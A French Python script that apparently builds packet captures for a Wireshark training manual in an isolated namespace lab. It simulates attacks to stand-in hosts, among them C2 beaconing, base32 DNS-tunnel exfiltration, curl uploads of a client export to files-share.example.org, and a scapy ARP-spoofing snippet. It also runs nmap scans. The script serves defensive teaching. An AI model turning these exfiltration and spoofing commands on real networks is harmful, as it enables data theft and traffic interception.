"""Produit les fichiers PCAPNG du manuel dans le laboratoire isolé (lab_reseau.sh).

Chaque scénario lance dumpcap sur br0 (le pont diffuse tout le trafic du segment
utilisateur, comme un port miroir), joue des échanges réels entre espaces de noms,
puis arrête la capture. Aucun trafic ne sort du conteneur.

Usage : python3 captures.py [nom_scenario ...]
"""
import os
import random
import signal
import subprocess
import sys
import time

ICI = os.path.dirname(os.path.abspath(__file__))
PCAPS = os.path.abspath(os.path.join(ICI, "..", "pcaps"))
DONNEES = os.path.join(PCAPS, "donnees")
RUN = "/tmp/lab-wireshark"
procs = []
os.makedirs("/run/sshd", exist_ok=True)


def ns(nom, cmd, attendre=True, **kw):
    full = ["env", "-u", "http_proxy", "-u", "https_proxy", "-u", "HTTP_PROXY", "-u", "HTTPS_PROXY",
            "-u", "no_proxy", "-u", "NO_PROXY", "-u", "ALL_PROXY", "-u", "all_proxy", "ip", "netns", "exec", nom] + (["bash", "-c", cmd] if isinstance(cmd, str) else cmd)
    if attendre:
        return subprocess.run(full, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, **kw).stdout
    p = subprocess.Popen(full, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
    procs.append(p)
    return p


def stop_services():
    while procs:
        p = procs.pop()
        try:
            os.killpg(p.pid, signal.SIGTERM)
        except ProcessLookupError:
            pass
    time.sleep(0.5)


class Capture:
    def __init__(self, nom, iface="br0", filtre=None):
        self.f = os.path.join(PCAPS, nom + ".pcapng")
        self.iface, self.filtre = iface, filtre

    def __enter__(self):
        if os.path.exists(self.f):
            os.remove(self.f)
        cmd = ["dumpcap", "-q", "-i", self.iface, "-w", self.f]
        if self.filtre:
            cmd += ["-f", self.filtre]
        self.p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(1.5)
        return self

    def __exit__(self, *a):
        time.sleep(1.0)
        self.p.send_signal(signal.SIGINT)
        self.p.wait()
        print("  ->", os.path.basename(self.f), subprocess.run(["capinfos", "-c", "-M", self.f],
              capture_output=True, text=True).stdout.split("\n")[1].strip())


def services(*roles):
    for r in roles:
        if r == "intranet":
            ns("srv", ["python3", f"{ICI}/services.py", "intranet"], False)
        elif r == "ftp":
            ns("srv", ["python3", f"{ICI}/services.py", "ftp"], False)
        elif r == "ssh":
            ns("srv", ["/usr/sbin/sshd", "-D", "-o", "ListenAddress=10.10.30.30", "-o", f"PidFile={RUN}/sshd.pid",
                       "-o", "PermitRootLogin=yes", "-o", f"AuthorizedKeysFile={RUN}/authorized_keys"], False)
        elif r == "c2":
            ns("inet", ["python3", f"{ICI}/services.py", "c2"], False)
        elif r == "depot":
            ns("inet", ["python3", f"{ICI}/services.py", "depot"], False)
        elif r == "portail13":
            ns("inet", ["python3", f"{ICI}/services.py", "portail", "1.3"], False)
        elif r == "portail12":
            ns("inet", ["python3", f"{ICI}/services.py", "portail", "1.2", "203.0.113.10", "portail"], False)
        elif r == "c2tls":
            ns("inet", ["python3", f"{ICI}/services.py", "portail", "1.3", "198.51.100.23", "c2"], False)
    time.sleep(1.5)


def vider_arp():
    for n in ("poste", "attaquant", "passerelle", "srv"):
        ns(n, "ip neigh flush all")


UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"


def s01_premiere_capture():
    services("intranet")
    vider_arp()
    with Capture("01_premiere_capture"):
        ns("poste", f"dhclient -r -pf {RUN}/dhc.pid -lf {RUN}/dhc.leases eth0; sleep 1; "
                    f"dhclient -1 -pf {RUN}/dhc.pid -lf {RUN}/dhc.leases eth0")
        time.sleep(1)
        ns("poste", "dig +short intranet.corp.example; ping -c 3 intranet.corp.example")
        ns("poste", f"curl -s -A '{UA}' http://intranet.corp.example/ -o /dev/null")
    stop_services()


def s02_dns():
    with Capture("02_dns"):
        for q in ("intranet.corp.example A", "portal.example.com A", "portal.example.com AAAA",
                  "example.com MX", "example.com TXT", "serveur-inconnu.corp.example A",
                  "portal.example.com A +tcp"):
            parts = q.split()
            ns("poste", f"dig {' '.join(parts[2:])} @10.10.20.1 {parts[0]} {parts[1]} >/dev/null")
            time.sleep(0.4)
    stop_services()


def s03_http():
    services("intranet")
    vider_arp()
    with Capture("03_http"):
        b = f"curl -s -A '{UA}' -o /dev/null http://intranet.corp.example"
        ns("poste", f"{b}/")
        ns("poste", f"{b}/login")
        ns("poste", f"curl -s -A '{UA}' -o /dev/null -d 'utilisateur=m.durand&motdepasse=Hiver2026%21' "
                    f"http://intranet.corp.example/login")
        ns("poste", f"curl -s -A '{UA}' -o /dev/null -H 'Cookie: SESSIONID=7f3c9a12e4b8' "
                    f"http://intranet.corp.example/accueil")
        ns("poste", f"{b}/ancien")
        ns("poste", f"{b}/admin/config.php")
        ns("poste", f"{b}/docs/rapport_trimestriel.pdf")
    stop_services()


def s04_tls():
    services("portail13", "c2tls")
    kl = os.path.join(PCAPS, "04_tls_cles.log")
    if os.path.exists(kl):
        os.remove(kl)
    with Capture("04_tls"):
        ns("poste", f"SSLKEYLOGFILE={kl} curl -s -A '{UA}' --cacert {DONNEES}/ca.crt -o /dev/null "
                    f"https://portal.example.com/")
        time.sleep(0.5)
        ns("poste", f"curl -s -k -A 'UpdateAgent/2.1' -o /dev/null https://198.51.100.23/api/v1/status")
    stop_services()
    services("portail12")
    with Capture("04b_tls12"):
        ns("poste", f"SSLKEYLOGFILE={kl}.12 curl -s --tlsv1.2 --tls-max 1.2 -A '{UA}' --cacert {DONNEES}/ca.crt "
                    f"-o /dev/null https://www.example.com/")
    stop_services()


def s05_ftp():
    services("ftp")
    with Capture("05_ftp"):
        ns("poste", "curl -s --ftp-pasv -u compta:Printemps2026! ftp://ftp.corp.example/ -o /dev/null")
        ns("poste", "curl -s --ftp-pasv -u compta:Printemps2026! ftp://ftp.corp.example/export_clients.csv -o /dev/null")
    stop_services()


def s06_ssh():
    if not os.path.exists(f"{RUN}/id_lab"):
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", f"{RUN}/id_lab"])
        subprocess.run(f"cp {RUN}/id_lab.pub {RUN}/authorized_keys; chmod 600 {RUN}/authorized_keys", shell=True)
    services("ssh")
    with Capture("06_ssh"):
        ns("poste", f"ssh -i {RUN}/id_lab -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
                    f"root@10.10.30.30 'uname -s; id -un'")
    stop_services()


def s07_icmp():
    vider_arp()
    with Capture("07_icmp"):
        ns("poste", "ping -c 3 10.10.30.20")
        ns("poste", "traceroute -n -q 1 -w 1 -m 4 203.0.113.10")
        ns("poste", "ping -c 2 -W 1 10.10.30.99")
        ns("poste", "dig +tries=1 +time=1 @10.10.30.20 portal.example.com")
    stop_services()


def s08_scan():
    services("intranet", "ftp", "ssh")
    vider_arp()
    with Capture("08_scan"):
        ns("attaquant", "nmap -n -sn 10.10.20.0/28")
        ns("attaquant", "nmap -n -Pn -sS --top-ports 100 10.10.30.20")
        ns("attaquant", "nmap -n -Pn -sT -p 21,22,23,80,443,445,3389 10.10.30.25")
        ns("attaquant", "nmap -n -Pn -sU -p 53,123,161 10.10.30.20")
    stop_services()


def s09_pertes():
    services("intranet")
    ns("passerelle", "iptables -A FORWARD -m statistic --mode random --probability 0.03 -j DROP")
    with Capture("09_tcp_pertes"):
        ns("poste", "curl -s -o /dev/null http://10.10.30.20/docs/archive_2026.bin")
    ns("passerelle", "iptables -F FORWARD")
    stop_services()


def s10_zero_window():
    serveur = (
        "import socket,time\n"
        "s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_RCVBUF,4096)\n"
        "s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1); s.bind(('10.10.30.20',9000)); s.listen(1)\n"
        "c,_=s.accept(); time.sleep(3)\n"
        "while True:\n"
        "  d=c.recv(1024)\n"
        "  if not d: break\n"
        "  time.sleep(0.05)\n")
    ns("srv", ["python3", "-c", serveur], False)
    time.sleep(1)
    with Capture("10_zero_window"):
        ns("poste", "python3 -c \"import socket;s=socket.create_connection(('10.10.30.20',9000));"
                    "s.sendall(b'X'*60000);import time;time.sleep(6);s.close()\"", timeout=60)
        time.sleep(1)
    stop_services()


def s11_rst_keepalive():
    services("intranet")
    client = (
        "import socket,struct,time\n"
        "s=socket.create_connection(('10.10.30.20',80))\n"
        "s.setsockopt(socket.SOL_SOCKET,socket.SO_KEEPALIVE,1)\n"
        "s.setsockopt(socket.IPPROTO_TCP,socket.TCP_KEEPIDLE,2)\n"
        "s.setsockopt(socket.IPPROTO_TCP,socket.TCP_KEEPINTVL,2)\n"
        "time.sleep(7)\n"
        "s.setsockopt(socket.SOL_SOCKET,socket.SO_LINGER,struct.pack('ii',1,0)); s.close()\n")
    with Capture("11_tcp_rst_keepalive"):
        ns("poste", "curl -s -m 2 http://10.10.30.20:8080/ -o /dev/null")
        ns("poste", ["python3", "-c", client])
    stop_services()


def s12_beacon():
    services("c2")
    r = random.Random(42)
    with Capture("12_beaconing"):
        for i in range(24):
            ns("poste", "curl -s -A 'Mozilla/4.0 (compatible; UpdateAgent 2.1)' -o /dev/null "
                        "'http://cdn-update.example.net/api/v1/status?id=PC-COMPTA-015'")
            time.sleep(5 + r.uniform(-0.4, 0.4))
    stop_services()


def s13_exfiltration():
    services("depot")
    secret = ("id;nom;ville;solde\n" * 20).encode()
    import base64
    b32 = base64.b32encode(secret).decode().rstrip("=").lower()
    morceaux = [b32[i:i + 48] for i in range(0, min(len(b32), 48 * 30), 48)]
    with Capture("13_exfiltration"):
        for i, m in enumerate(morceaux):
            ns("poste", f"dig +short +tries=1 @10.10.20.1 {m}.{i:03d}.cdn-update.example.net TXT >/dev/null")
            time.sleep(0.2)
        ns("poste", f"head -c 400000 {DONNEES}/archive_2026.bin > {RUN}/sauvegarde.dat; "
                    f"curl -s -A 'curl/8.5.0' -o /dev/null -F 'f=@{RUN}/sauvegarde.dat' "
                    f"http://files-share.example.org/upload")
    stop_services()


def s14_arp_spoof():
    services("intranet")
    vider_arp()
    spoof = (
        "from scapy.all import ARP, Ether, sendp\n"
        "import time\n"
        "for i in range(8):\n"
        "  sendp(Ether(src='00:0c:29:9b:42:66',dst='00:0c:29:3a:1f:15')/ARP(op=2,hwsrc='00:0c:29:9b:42:66',"
        "psrc='10.10.20.1',hwdst='00:0c:29:3a:1f:15',pdst='10.10.20.15'),iface='eth0',verbose=0)\n"
        "  time.sleep(1)\n")
    ns("attaquant", "sysctl -qw net.ipv4.ip_forward=1; sysctl -qw net.ipv4.conf.all.send_redirects=0; "
                    "sysctl -qw net.ipv4.conf.eth0.send_redirects=0")
    with Capture("14_arp_spoofing"):
        ns("poste", "ping -c 1 10.10.20.1; curl -s -o /dev/null http://10.10.30.20/")
        p = ns("attaquant", ["python3", "-c", spoof], False)
        time.sleep(2.5)
        ns("poste", "curl -s -o /dev/null http://10.10.30.20/login; ping -c 2 10.10.30.20")
        p.wait()
    ns("attaquant", "sysctl -qw net.ipv4.ip_forward=0")
    vider_arp()
    stop_services()


def s15_incident():
    services("c2", "depot", "intranet", "ftp", "ssh")
    vider_arp()
    r = random.Random(7)
    with Capture("15_incident_complet"):
        ns("poste", f"curl -s -A '{UA}' -o /dev/null http://intranet.corp.example/")
        time.sleep(1)
        ns("poste", f"curl -s -A '{UA}' -o /dev/null http://cdn-update.example.net/dl/facture_novembre.zip")
        time.sleep(2)
        ns("poste", "curl -s -A 'Mozilla/4.0 (compatible; UpdateAgent 2.1)' -o /dev/null "
                    "http://cdn-update.example.net/dl/maj_agent.bin")
        for i in range(6):
            ns("poste", "curl -s -A 'Mozilla/4.0 (compatible; UpdateAgent 2.1)' -o /dev/null "
                        "'http://cdn-update.example.net/api/v1/status?id=PC-COMPTA-015'")
            time.sleep(4 + r.uniform(-0.3, 0.3))
        ns("poste", "nmap -n -Pn -sT -p 21,22,80,445,3389 10.10.30.20-30")
        ns("poste", "curl -s --ftp-pasv -u compta:Printemps2026! "
                    f"ftp://ftp.corp.example/export_clients.csv -o {RUN}/export.csv")
        for i in range(3):
            ns("poste", "curl -s -A 'Mozilla/4.0 (compatible; UpdateAgent 2.1)' -o /dev/null "
                        "'http://cdn-update.example.net/api/v1/status?id=PC-COMPTA-015'")
            time.sleep(4 + r.uniform(-0.3, 0.3))
        ns("poste", f"curl -s -A 'curl/8.5.0' -o /dev/null -F 'f=@{RUN}/export.csv' "
                    "http://files-share.example.org/upload")
    stop_services()


SCENARIOS = {k[4:]: v for k, v in sorted(globals().items()) if k.startswith("s") and k[1:3].isdigit()}

if __name__ == "__main__":
    os.makedirs(RUN, exist_ok=True)
    if not os.path.exists(os.path.join(DONNEES, "archive_2026.bin")):
        rr = random.Random(3)
        with open(os.path.join(DONNEES, "archive_2026.bin"), "wb") as f:
            f.write(bytes(rr.randrange(256) for _ in range(1500000)))
    choix = sys.argv[1:] or list(SCENARIOS)
    for nom in choix:
        print("Scénario", nom)
        SCENARIOS[nom]()
